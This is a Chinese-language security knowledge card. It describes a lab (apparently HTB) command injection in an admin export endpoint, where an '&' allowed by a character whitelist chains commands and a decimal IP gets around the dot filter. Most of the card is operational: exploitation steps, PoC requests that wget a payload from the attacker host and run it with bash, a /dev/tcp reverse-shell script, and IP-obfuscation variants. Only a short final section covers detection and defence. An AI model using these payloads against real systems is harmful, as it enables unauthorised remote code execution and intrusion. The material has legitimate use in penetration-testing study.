---
id: web-generic-command-injection-amp-decimal-ip-wget-reverse-shell
title: 命令注入字符白名单仅允许小写字母数字与 & 斜杠：用 & 拼接命令、十进制 IP 绕过点号过滤，wget 落地脚本后 bash 反弹
type: scenario
domain: web
path: web/generic
technique: command-injection-whitelist-amp-ip-obfuscation
aliases:
- 导出接口命令注入
- 表名参数命令注入
- 白名单只允许字母数字
- 十进制 IP 绕过
- 命令注入 wget 反弹 shell
tags:
- command-injection
- whitelist-bypass
- shell
- ampersand
- decimal-ip
- ip-obfuscation
- wget
- reverse-shell
- csv-export
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V734
  verified_at: '2026-11-14T06:33:52+08:00'
  notes: 已对照 11907 原文与 15 张图片核对：/admin/export 表名白名单 [a-z0-9&\s\/] 报错、users%26id 回显 uid=1001(algernon)、十进制 IP 168431106、wget 下载 rev 与 bash rev 反弹流程均一致（截图 13/14 实际请求为 us%26wget+... 与 us%26ls，正文用 b%26bash+rev，前缀仅为无效表名占位，不影响链）。原文为 HTB 靶机 walkthrough，无组件版本与 CVE，未设 affected_versions；rev 脚本原文 10.0.14.2 为笔误，卡内按实际 10.10.14.2 修正。未验证点：未实际复现目标环境。
---

## 一句话结论

导出功能把 `table` 参数直接拼进 shell 命令，校验正则只允许 `[a-z0-9&\s/]`；但 `&` 在 shell 中本身就是命令分隔符，`table=users%26id` 即执行任意命令（回显 `uid=1001(algernon)`）。由于过滤禁掉了 `.`、`;`、`$`、引号等字符，用整数形式的 IP（`168431106` 等价 `10.10.14.2`）配合 `wget` 从攻击机下载小写文件名的反弹脚本，再 `bash rev` 执行，即可在字符白名单下拿到反弹 shell。

## 原理

- **白名单把命令分隔符当无害字符放行**：过滤意图是“表名只含字母数字和少量符号”，但 `&` 在 shell 里表示命令分隔（`cmd1 & cmd2`）。后端用字符串拼接执行 shell（如 `system("... $table ...")`、`exec`/`execa` 拼参），`users&id` 会被解析成两条命令，第二条 `id` 的输出随导出响应回显，形成命令注入 oracle。
- **字符集约束决定了绕法**：白名单只允许小写字母、数字、`&`、`/` 与空白（`\s`）。不能写 `.`（点分 IP、文件名扩展名、路径穿越）、`;`、`|`、`$`、反引号、引号、大写字母，也无法直接写 `http://`。因此需要一种只用 `[a-z0-9/&空格]` 就能完成“下载 + 执行”的语法。
- **十进制 IP 绕过点号**：`inet_aton` 兼容的整数形式地址 `168431106` 被 Linux/Windows 网络栈等价解析为 `10.10.14.2`（`ping 168431106` 即 ping 通 10.10.14.2）。`wget 168431106/rev` 因此从攻击机根路径拉取文件，整条命令不含任何非法字符；URL 中 `+` 解码为空格，空格在白名单内。
- **落地再执行，避开内容过滤**：反弹脚本内容走 HTTP 传输，不受 URL 字符白名单约束；文件名取 `rev`（纯小写字母）。`bash rev` 全部由白名单字符组成，脚本以 web 进程身份执行，`bash -i >& /dev/tcp/...` 建立反弹连接。
- **同类 IP 混淆还有六进制/八进制/短写**：`0x7f000001`、`017700000001`、`127.1` 等，可用于只禁点号或只匹配标准点分格式的过滤。

## 触发条件

- 用户可控参数（表名、文件名、导出参数等）被拼接进 shell 命令执行（`system`/`popen`/`exec`/`execa`/`child_process.exec` 等）。
- 过滤为字符白名单且错误地把 `&`（或换行、`;`、`|` 等）纳入允许集；或白名单之外仍存在可用的命令分隔语法。
- 目标可写临时目录、可出网（或内网有可访问的 HTTP 服务）；无出网时可用 DNS 外带或写 web 目录。

## 利用步骤

1. 在 `table` 参数后加双引号（`table=users"`）触发错误，拿到白名单提示 `only characters in the range of [a-z0-9&\s\/] are allowed`，确认字符集。
2. 发送 `GET /admin/export?table=users%26id`，响应中出现 `uid=1001(algernon) gid=1001(algernon)`，确认 `&` 拼接命令执行成功。
3. 攻击机启动 HTTP 服务，根目录放置反弹脚本 `rev`（文件名全小写）；另起 `nc -lvp 2333` 监听。
4. 发送 `GET /admin/export?table=b%26wget+168431106/rev`，把脚本下载到目标当前工作目录（响应 200/脚本列表可见 `rev`）。
5. 发送 `GET /admin/export?table=b%26bash+rev`，目标执行脚本，nc 收到反向 shell。
6. `cd .. && cat user.txt` 读取用户 flag，进入提权阶段（本靶机后续为 sudo npm 提权，见关联卡）。

## PoC

```http
GET /admin/export?table=users%26id HTTP/1.1
Host: target:8000
```

```
uid=1001(algernon) gid=1001(algernon) groups=1001(algernon)
1|RickA|fdc8cd4cff2c19e0d1022e78481ddf36|1
```

十进制 IP 换算（10.10.14.2）：

```
10*256^3 + 10*256^2 + 14*256 + 2 = 168431106
```

`rev` 脚本（攻击机 HTTP 根目录）：

```bash
#! /bin/bash
bash -i >& /dev/tcp/10.10.14.2/2333 0>&1
```

```http
GET /admin/export?table=b%26wget+168431106/rev HTTP/1.1
GET /admin/export?table=b%26bash+rev HTTP/1.1
```

## 变体与关联

- 若 `&` 被禁，可尝试换行 `%0a`、`;`、`|`、`$()`、反引号，取决于白名单实际字符集；Windows 目标对应 `&`、`|`、`&&`、`||`。
- IP 混淆变体：六进制 `0x0a0a0e02`、八进制、短写 `10.10.14.2`→`168431106`、域名（若允许字母但禁数字点号时反向）。
- 无 wget 时可用 `curl`、`busybox wget`、`/dev/tcp` 直接读取；无出网时把命令输出重定向到 web 目录再读取（重定向 `>` 若被白名单禁止则不可用）。
- 关联：[[web-nodejs-child-process-exec-keyword-waf-spawn-bypass]]（Node.js 侧命令执行 API 替换绕过）、[[ctf-web-noecho-ping-base64-dns-exfil]]（无回显命令执行的 DNS 外带）、[[pentest-privilege-escalation-sudo-npm-local-package-preinstall]]（本靶机后续提权步骤）。

## 检测与防御

- 不要拼接 shell：表名等输入用严格枚举白名单映射（`bookings→表名常量`），或使用参数化 API/`spawn` 数组形式，禁止经过 shell。
- 字符白名单必须显式拒绝所有 shell 元字符：`& ; | $ \` ' " ( ) < > * ? { } [ ] ~ ! # 换行空格`；先解码再校验，且校验后不得再拼接。
- 导出服务以最小权限运行、禁止出网，临时目录不可写或定期清理；wget/curl/bash 等命令做审计与告警。
- 监控导出接口中的异常参数（`%26`、换行、超长 table 值、数字形式 IP）与 web 进程发起的外联连接。
